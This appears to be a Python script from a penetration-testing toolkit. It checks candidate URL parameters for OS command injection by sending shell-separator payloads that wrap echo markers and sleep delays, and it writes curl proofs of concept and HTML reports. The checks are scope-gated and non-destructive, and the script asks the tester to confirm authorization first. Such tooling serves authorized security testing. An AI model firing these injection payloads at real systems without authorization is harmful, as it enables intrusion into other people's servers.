#!/usr/bin/env python3
"""verify/rce.py -- command-injection / RCE verification against an UNDERTOW
engagement's own recon output.

    python3 verify/rce.py <engagement_folder> [--timeout 10] [--delay 0.2]
                          [--max-candidates 150] [--time-delay 3.0]
                          [--time-repeats 2] [--no-time] [--no-browser]

Same explicitly-invoked, scope-gated pattern as verify/xss.py, sqli.py,
lfi.py, ssrf.py, ssti.py, redirect.py and idor.py. It sends real injection
payloads at in-scope hosts -- the highest-care class in verify/: confirm the
engagement's authorization covers active exploitation testing first.
Payloads are strictly non-destructive and read-only: no rm/del/drop/kill,
no writes, nothing state-changing.

Methodology, per scope-gated (url, param) candidate:

  1. Control request: the parameter gets a benign random value; its body and
     timing are the "no hit" baseline.

  2. Marker-output probes (fast, primary): shell-injection templates wrap
     an `echo <random marker>` in the classic separators:
       utw; echo TOKEN      utw|echo TOKEN      utw&&echo TOKEN
       $(echo TOKEN)        `echo TOKEN`        utw<newline>echo TOKEN
     A response ONLY counts when the marker survives after scrubbing our own
     payload echo out of the response (pages that echo the input -- e.g. a
     diagnostics console printing "Unsupported command: <input>" -- would
     otherwise false-positive on the marker sitting inside the echoed
     command). Confirmation also repeats the probe with a second fresh
     marker.

  3. Delay-based canaries (last resort, skipped with --no-time): the same
     templates wrap `sleep N`; the sleep payload must take >= 90% of the
     requested delay and >= 2x the slower of (zero-delay control, baseline)
     across --time-repeats samples -- a single slow response is never
     evidence (same discipline as sqli.py's time tier).

  4. Synthetic `=FUZZ` placeholder params (Stage 6b gf-triage URLs) are
     dropped from the probe URL (same shadowing fix as the other verifiers).

Output: Loot/verification/rce/rce_verification.txt + .json + an overview
all_findings.html plus one poc.html folder per confirmed finding.
"""
from __future__ import annotations

import argparse
import base64
import html
import json
import random
import shlex
import sys
import time
from pathlib import Path
from urllib.parse import parse_qsl, quote, quote_plus, urlsplit, urlunsplit

import requests

sys.path.insert(0, str(Path(__file__).resolve().parent))
import common  # noqa: E402


def _token(prefix: str = "utw") -> str:
    return prefix + "".join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=12))


def _quoted(token: str) -> str:
    """The marker as two adjacent single-quoted shell words: the shell
    concatenates them into the token (`'utwAB''CDxxxx'` -> `utwABCDxxxx`),
    but the literal token never appears in the request payload itself. A
    response that merely echoes/splits our input (error messages quoting a
    fragment, JSON-escaped echoes) can therefore never contain the marker --
    only actual shell execution produces it."""
    mid = max(1, len(token) // 2)
    return "'" + token[:mid] + "''" + token[mid:] + "'"


MARKER_TEMPLATES = (
    ("semicolon", lambda tok: f"utw; echo {_quoted(tok)}"),
    ("pipe", lambda tok: f"utw|echo {_quoted(tok)}"),
    ("and", lambda tok: f"utw&&echo {_quoted(tok)}"),
    ("subshell", lambda tok: f"$(echo {_quoted(tok)})"),
    ("backtick", lambda tok: f"`echo {_quoted(tok)}`"),
    ("newline", lambda tok: f"utw\necho {_quoted(tok)}"),
)
TIME_TEMPLATES = (
    ("semicolon", "utw; sleep {sec}"),
    ("pipe", "utw|sleep {sec}"),
    ("and", "utw&&sleep {sec}"),
    ("subshell", "$(sleep {sec})"),
    ("backtick", "`sleep {sec}`"),
    ("newline", "utw\nsleep {sec}"),
)


def probe_url(cand: "common.Candidate", value: str) -> str:
    """cand.url with `cand.param` set to `value`, dropping other params whose
    value is the synthetic "FUZZ" placeholder."""
    parts = urlsplit(cand.url)
    pairs = parse_qsl(parts.query, keep_blank_values=True)
    rendered: list[str] = []
    replaced = False
    for k, v in pairs:
        if k == cand.param and not replaced:
            rendered.append(f"{quote(k)}={quote(value, safe='')}")
            replaced = True
        elif k == cand.param:
            continue
        elif v == "FUZZ":
            continue
        else:
            rendered.append(f"{quote(k)}={quote(v, safe='')}")
    if not replaced:
        rendered.append(f"{quote(cand.param)}={quote(value, safe='')}")
    return urlunsplit(parts._replace(query="&".join(rendered)))


def _payload_variants(payload: str) -> set[str]:
    """Forms our own payload can take in a response (raw, HTML-escaped,
    JSON-escaped, URL-encoded, newline-normalised) -- all removed before
    searching for the marker as defence in depth."""
    variants = {
        payload, html.unescape(payload), html.escape(payload),
        json.dumps(payload)[1:-1],
        quote(payload, safe=""), quote_plus(payload, safe=""),
        payload.replace("\n", " "), payload.replace("\n", ""),
        payload.replace("\n", "\\n"),
    }
    expanded = set()
    for v in variants:
        expanded.add(v)
        expanded.add(html.escape(v))
        expanded.add(html.unescape(v))
    return {v for v in expanded if v}


def scrub_echo(text: str, payload: str) -> str:
    out = text or ""
    for variant in sorted(_payload_variants(payload), key=len, reverse=True):
        out = out.replace(variant, "")
    return out


def send_probe(session, cand: "common.Candidate", hosts: set[str], value: str,
               timeout: float):
    url = probe_url(cand, value)
    if not common.is_inscope_url(url, hosts):
        return None, "off-scope probe URL"
    started = time.monotonic()
    try:
        if cand.method == "POST":
            data: dict[str, str] = {}
            for k, v in parse_qsl(urlsplit(cand.url).query, keep_blank_values=True):
                if k == cand.param:
                    data[k] = value
                elif v != "FUZZ":
                    data[k] = v
            if cand.param not in data:
                data[cand.param] = value
            resp = session.post(cand.url.split("?", 1)[0], data=data,
                                timeout=timeout, allow_redirects=True)
        else:
            resp = common.get_inscope(session, url, hosts, timeout=timeout)
    except (requests.exceptions.RequestException, ValueError) as exc:
        return None, str(exc)
    elapsed = time.monotonic() - started
    return {"url": url, "status": resp.status_code, "text": resp.text,
            "length": len(resp.content), "elapsed": elapsed}, None


def build_poc_curl(cand: "common.Candidate", value: str, probe: str) -> str:
    if cand.method == "POST":
        base = cand.url.split("?", 1)[0]
        return (f"curl -sk -X POST --data-urlencode "
                f"{shlex.quote(f'{cand.param}={value}')} {shlex.quote(base)}")
    return f"curl -sk {shlex.quote(probe)}"


def run_candidate(session, cand: "common.Candidate", hosts: set[str], args) -> dict:
    attempts: list[dict] = []
    control_value = _token("utw-rce-ctl-")
    time.sleep(args.delay)
    ctrl, err = send_probe(session, cand, hosts, control_value, args.timeout)
    if err or ctrl is None:
        return {"error": err or "no control response", "attempts": []}
    control_text = ctrl["text"]
    baseline_elapsed = ctrl["elapsed"]
    attempts.append({"variant": "control", "status": ctrl["status"],
                     "length": ctrl["length"], "elapsed": round(ctrl["elapsed"], 2)})

    # ---- marker-output probes
    for name, template in MARKER_TEMPLATES:
        tok = _token()
        payload = template(tok)
        time.sleep(args.delay)
        res, err = send_probe(session, cand, hosts, payload, args.timeout)
        if err or res is None:
            attempts.append({"variant": f"marker_{name}", "payload": payload,
                             "error": err or "no response"})
            continue
        scrubbed = scrub_echo(res["text"], payload)
        matched = tok in scrubbed and tok not in control_text
        rec = {"variant": f"marker_{name}", "payload": payload,
               "status": res["status"], "length": res["length"],
               "marker_echoed": matched}
        attempts.append(rec)
        if not matched:
            continue
        # Confirmation: a second fresh marker through the same template must
        # also come back as real output.
        tok2 = _token()
        payload2 = template(tok2)
        time.sleep(args.delay)
        res2, err2 = send_probe(session, cand, hosts, payload2, args.timeout)
        if err2 or res2 is None:
            continue
        if tok2 not in scrub_echo(res2["text"], payload2) or tok2 in control_text:
            continue
        rec["reproduced"] = True
        return {
            "confirmed": True, "verdict": "confirmed_rce",
            "technique": "marker_output", "variant": name,
            "evidence_name": f"marker_output_{name}",
            "evidence_payload": payload,
            "evidence_signature": (f"command output marker {tok!r} appeared after scrubbing "
                                   f"the echoed payload; reproduced with a second fresh marker"),
            "probe_url": res["url"], "attempts": attempts,
        }

    # ---- delay-based canaries (last resort)
    if not args.no_time:
        for name, template in TIME_TEMPLATES:
            delay_s = args.time_delay
            payload = template.format(sec=delay_s)
            time.sleep(args.delay)
            res, err = send_probe(session, cand, hosts, payload, args.timeout)
            if err or res is None:
                attempts.append({"variant": f"time_{name}", "payload": payload,
                                 "error": err or "no response"})
                continue
            rec = {"variant": f"time_{name}", "payload": payload,
                   "status": res["status"], "elapsed": round(res["elapsed"], 2)}
            attempts.append(rec)
            if res["elapsed"] < 0.9 * delay_s:
                continue
            control_payload = template.format(sec=0)
            time.sleep(args.delay)
            ctl_res, ctl_err = send_probe(session, cand, hosts, control_payload, args.timeout)
            control_elapsed = ctl_res["elapsed"] if ctl_res and not ctl_err else baseline_elapsed
            floor = 2 * max(control_elapsed, baseline_elapsed, 0.01)
            samples = [res["elapsed"]]
            for _ in range(max(0, args.time_repeats - 1)):
                time.sleep(args.delay)
                again, again_err = send_probe(session, cand, hosts, payload, args.timeout)
                if again_err or again is None:
                    samples = []
                    break
                samples.append(again["elapsed"])
            if len(samples) < args.time_repeats:
                continue
            if all(s >= 0.9 * delay_s and s >= floor for s in samples):
                rec["reproduced"] = True
                return {
                    "confirmed": True, "verdict": "confirmed_rce",
                    "technique": "time_delay", "variant": name,
                    "evidence_name": f"time_delay_{name}",
                    "evidence_payload": payload,
                    "evidence_signature": (
                        f"sleep payload delayed every sample ({[round(s, 2) for s in samples]}s) "
                        f"past the requested floor ({delay_s}s) and 2x the zero-delay control "
                        f"({round(control_elapsed, 2)}s)"),
                    "probe_url": res["url"], "attempts": attempts,
                    "timing_delta_s": round(min(samples) - control_elapsed, 2),
                }
    return {"confirmed": False, "verdict": "no_signal", "attempts": attempts}


# --------------------------------------------------------------- PoC documents

def build_poc_html(cand: "common.Candidate", row: dict, poc_url: str) -> str:
    host = urlsplit(cand.url).hostname or cand.url
    esc_param = html.escape(cand.param)
    esc_url = html.escape(cand.url)
    esc_curl = html.escape(row["poc_curl"])
    esc_payload = html.escape(row["evidence_payload"])
    esc_sig = html.escape(str(row.get("evidence_signature") or ""))
    description = (
        f"The <code>{esc_param}</code> parameter ({cand.method}) at {esc_url} reaches an "
        f"operating-system command interpreter: the payload <code>{esc_payload}</code> was "
        f"executed by the server. {esc_sig}"
    )
    impact = (
        "Arbitrary command execution on the server lets an attacker read data, pivot to "
        "internal systems, or take over the host. Payloads sent to produce this PoC are "
        "strictly non-destructive and read-only (echo marker / sleep delay only) -- further "
        "exploitation was not attempted and should proceed only under this engagement's "
        "written authorization."
    )
    steps = [
        "Run the PoC command above from a terminal with network access to the target "
        "(reproduces the confirming request standalone).",
        "Compare the response against a baseline request using the parameter's original value.",
        "Observe the command output marker in the response (or the measurable delay for a "
        "time-based confirmation).",
    ]
    environment = [
        "curl (or any HTTP client)",
        f"Target: {html.escape(host)}",
        f"Technique: {html.escape(str(row.get('technique')))}",
    ]
    return common.render_poc_html(
        title=f"Command Injection / RCE PoC - {host}",
        vuln_type="OS Command Injection / Remote Code Execution",
        target=host, source=cand.source, method=cand.method, param=cand.param,
        severity="Critical", description=description, impact=impact,
        poc_block=f"<pre><code>{esc_curl}</code></pre><p>{esc_sig}</p>",
        steps=steps, environment=environment,
    )


ALL_FINDINGS_CSS = """
:root{color-scheme:light;--bg:#f9f9f7;--surface:#fcfcfb;--text:#0b0b0b;
  --muted:#898781;--border:rgba(11,11,11,.1);--accent:#2a78d6;
  --crit:#d03b3b;--warn:#fab219;--good:#0ca30c}
@media(prefers-color-scheme:dark){:root{color-scheme:dark;--bg:#0d0d0d;
  --surface:#1a1a19;--text:#fff;--muted:#898781;--border:rgba(255,255,255,.1)}}
*{box-sizing:border-box}body{margin:0;background:var(--bg);color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",sans-serif;font-size:14px;line-height:1.5}
header{background:var(--surface);border-bottom:1px solid var(--border);
  padding:18px 28px}h1{margin:0;font-size:18px;letter-spacing:.04em}
header .sub{color:var(--muted);font-size:12px;margin-top:2px}
main{max-width:1000px;margin:0 auto;padding:20px 24px 60px}
.stats{color:var(--muted);font-size:12px;margin-bottom:14px}
.card{background:var(--surface);border:1px solid var(--border);border-radius:8px;
  padding:16px 18px;margin-bottom:14px}
.head{display:flex;gap:8px;align-items:center;flex-wrap:wrap;margin-bottom:6px}
.title{font-weight:650;font-size:14px;word-break:break-all;margin:4px 0 2px}
.meta{color:var(--muted);font-size:12px;margin-bottom:6px}
code{background:var(--bg);padding:1px 6px;border-radius:4px;font-size:12px}
.badge{display:inline-flex;padding:2px 8px;border-radius:4px;font-size:10.5px;
  font-weight:700;text-transform:uppercase;background:rgba(12,163,12,.14);color:var(--good)}
.badge.ev{background:rgba(42,120,214,.14);color:var(--accent)}
.payload{background:var(--bg);border:1px solid var(--border);border-radius:6px;
  padding:8px 10px;font-size:12px;overflow-x:auto;white-space:pre-wrap;
  word-break:break-all;margin:6px 0}
.actions{display:flex;gap:8px;flex-wrap:wrap;margin:8px 0}
.btn{display:inline-block;padding:6px 12px;border-radius:6px;border:1px solid var(--border);
  text-decoration:none;color:var(--text);font-size:12.5px}
.btn.primary{background:var(--accent);border-color:var(--accent);color:#fff;font-weight:600}
.empty{color:var(--muted);font-style:italic}
"""


def build_all_findings_html(root: Path, rows: list[dict]) -> str:
    confirmed = [r for r in rows if r.get("confirmed")]
    cards: list[str] = []
    for r in confirmed:
        actions = []
        if r.get("poc_url"):
            actions.append(
                f'<a class="btn primary" href="{html.escape(r["poc_url"], quote=True)}" '
                f'target="_blank" rel="noopener">Open PoC URL &rarr;</a>')
        if r.get("poc_html"):
            parts = str(r["poc_html"]).replace("\\", "/").split("/")
            rel = "/".join(parts[-2:]) if len(parts) >= 2 else parts[-1]
            actions.append(f'<a class="btn" href="{html.escape(rel, quote=True)}">PoC page</a>')
        cards.append(f"""
  <div class="card">
    <div class="head">
      <span class="badge">confirmed</span>
      <span class="badge ev">{html.escape(str(r.get('technique') or ''))}</span>
    </div>
    <div class="title">{html.escape(r.get("method", ""))} {html.escape(r.get("url", ""))}</div>
    <div class="meta">parameter <code>{html.escape(str(r.get("param", "")))}</code>
      &middot; source {html.escape(str(r.get("source", "")))} &middot; {html.escape(str(r.get('evidence_name') or ''))}</div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_payload") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("evidence_signature") or ""))}</code></div>
    <div class="payload"><code>{html.escape(str(r.get("poc_curl") or ""))}</code></div>
    <div class="actions">{"".join(actions)}</div>
  </div>""")
    body = "".join(cards) if cards else '<div class="empty">no confirmed command-injection findings</div>'
    return f"""<!doctype html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>UNDERTOW — confirmed command injection findings</title>
<style>{ALL_FINDINGS_CSS}</style></head>
<body>
<header><h1>UNDERTOW — confirmed command injection / RCE findings</h1>
<div class="sub">{html.escape(str(root))}</div></header>
<main>
<div class="stats">{len(confirmed)} confirmed finding(s) of {len(rows)} candidate(s) tested</div>
{body}
</main></body></html>
"""


def _safe_text(s: str) -> str:
    return "".join(c if c in ("\n", "\t") or ord(c) >= 32 else f"\\x{ord(c):02x}" for c in s)


# --------------------------------------------------------------- main

def main() -> int:
    ap = argparse.ArgumentParser(prog="verify/rce.py", description=__doc__.splitlines()[0])
    ap.add_argument("engagement_folder")
    ap.add_argument("--timeout", type=float, default=10.0)
    ap.add_argument("--delay", type=float, default=0.2)
    ap.add_argument("--max-candidates", type=int, default=150)
    ap.add_argument("--time-delay", type=float, default=3.0,
                    help="seconds of sleep for delay-based canaries (default 3)")
    ap.add_argument("--time-repeats", type=int, default=2,
                    help="sleep samples required to confirm (default 2, minimum 2)")
    ap.add_argument("--no-time", action="store_true",
                    help="skip the delay-based canary tier entirely (slow)")
    ap.add_argument("--no-browser", action="store_true")
    args = ap.parse_args()
    if args.time_repeats < 2:
        print("error: --time-repeats must be >= 2 -- a single slow response is never evidence",
              file=sys.stderr)
        return 1

    root = Path(args.engagement_folder).resolve()
    if not root.is_dir():
        print(f"error: {root} is not a directory", file=sys.stderr)
        return 1

    print("[!] verify/rce.py sends live command-injection canaries at in-scope hosts.")
    print("[!] Confirm this engagement's authorization covers active exploitation")
    print("[!] testing, not just recon, before continuing. Payloads are non-destructive.\n")

    hosts = common.inscope_hosts(root)
    candidates = common.load_candidates(root, "rce", hosts)
    if not candidates:
        print("no RCE candidates found (checked Loot/vuln_candidates/rce.txt, "
              "Loot/x8.txt / Loot/arjun.txt, Loot/params.txt) -- nothing to verify.")
        return 0
    if len(candidates) > args.max_candidates:
        print(f"[*] {len(candidates)} candidates found, capping at --max-candidates "
              f"{args.max_candidates}")
        candidates = candidates[: args.max_candidates]
    else:
        print(f"[*] {len(candidates)} candidates to test")

    session = common.build_session()
    report_rows: list[dict] = []
    finding_index = 0

    for i, cand in enumerate(candidates, 1):
        print(f"[{i}/{len(candidates)}] {cand.method} {cand.url[:110]} param={cand.param} "
              f"(source: {cand.source})")
        try:
            result = run_candidate(session, cand, hosts, args)
        except Exception as exc:  # noqa: BLE001 -- one bad target must cost one row
            result = {"error": f"{type(exc).__name__}: {exc}", "attempts": []}
        base_row = {
            "url": cand.url, "param": cand.param, "method": cand.method,
            "source": cand.source, "confirmed": False, "verdict": None,
            "technique": None, "evidence_name": None, "evidence_payload": None,
            "evidence_signature": None, "poc_curl": None, "poc_url": None,
            "screenshot": None, "poc_html": None,
        }
        if "error" in result and result.get("error"):
            base_row.update(verdict="request_error", error=result["error"])
            print(f"    -> request error: {result['error']}")
            report_rows.append(base_row)
            continue
        if result.get("confirmed"):
            finding_index += 1
            host = urlsplit(cand.url).hostname or cand.url
            finding_dir = common.finding_folder(root, "rce", finding_index,
                                                host, cand.param)
            poc_url = result["probe_url"]
            poc_curl = build_poc_curl(cand, result["evidence_payload"], poc_url)
            base_row.update(
                confirmed=True, verdict="confirmed_rce",
                technique=result["technique"],
                evidence_name=result["evidence_name"],
                evidence_payload=result["evidence_payload"],
                evidence_signature=result["evidence_signature"],
                poc_curl=poc_curl,
                poc_url=poc_url if cand.method == "GET" else None,
                attempts=result.get("attempts", []),
            )
            print(f"    -> CONFIRMED ({result['technique']}/{result['variant']}): "
                  f"{result['evidence_signature']}")
            print(f"       PoC: {poc_curl}")
            poc_html_path = finding_dir / "poc.html"
            poc_html_path.write_text(build_poc_html(cand, base_row, poc_url),
                                     encoding="utf-8")
            base_row["poc_html"] = str(poc_html_path.relative_to(root)).replace("\\", "/")
            print(f"       PoC page: {base_row['poc_html']}")
        else:
            base_row.update(verdict=result.get("verdict") or "no_signal",
                            attempts=result.get("attempts", []))
            print(f"    -> verdict: {base_row['verdict']}")
        report_rows.append(base_row)

    out_dir = root / "Loot" / "verification" / "rce"
    out_dir.mkdir(parents=True, exist_ok=True)
    out_json = out_dir / "rce_verification.json"
    out_txt = out_dir / "rce_verification.txt"
    all_html = out_dir / "all_findings.html"
    out_json.write_text(json.dumps(report_rows, indent=2), encoding="utf-8")
    all_html.write_text(build_all_findings_html(root, report_rows), encoding="utf-8")

    lines = [
        "UNDERTOW verify/rce.py -- command-injection / RCE verification",
        f"engagement: {root}",
        f"candidates tested: {len(report_rows)}",
        "",
        "Verdicts: confirmed_rce (marker-output echo survived payload-echo scrubbing and "
        "reproduced with a second fresh marker, or sleep-delay floor + 2x control across "
        "repeated samples) | no_signal | request_error.",
        "Payloads are non-destructive read-only canaries (echo marker / sleep delay).",
        "=" * 70,
        "",
    ]
    for row in report_rows:
        lines.append(f"URL: {row['url']}")
        lines.append(f"  param={row['param']} method={row['method']} source={row['source']}")
        if row.get("error"):
            lines.append(f"  ERROR: {_safe_text(row['error'])}")
            lines.append("")
            continue
        lines.append(f"  verdict: {row['verdict']}")
        if row.get("confirmed"):
            lines.append(f"  CONFIRMED ({row['technique']}): {_safe_text(row['evidence_payload'])}")
            lines.append(f"  evidence: {_safe_text(str(row.get('evidence_signature')))}")
            lines.append(f"  PoC: {row['poc_curl']}")
            if row.get("poc_url"):
                lines.append(f"  one-click PoC URL: {row['poc_url']}")
            if row.get("poc_html"):
                lines.append(f"  standalone PoC page: {row['poc_html']}")
        for a in row.get("attempts", []):
            if "error" in a:
                lines.append(f"    [{a['variant']}] request error: {_safe_text(a['error'])}")
                continue
            lines.append(f"    [{a['variant']}] status={a.get('status')} len={a.get('length')} "
                         f"elapsed={a.get('elapsed')} marker={a.get('marker_echoed')}")
        lines.append("")

    out_txt.write_text("\n".join(lines), encoding="utf-8")
    print(f"\nwrote {out_txt}")
    print(f"wrote {out_json}")
    print(f"wrote {all_html}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
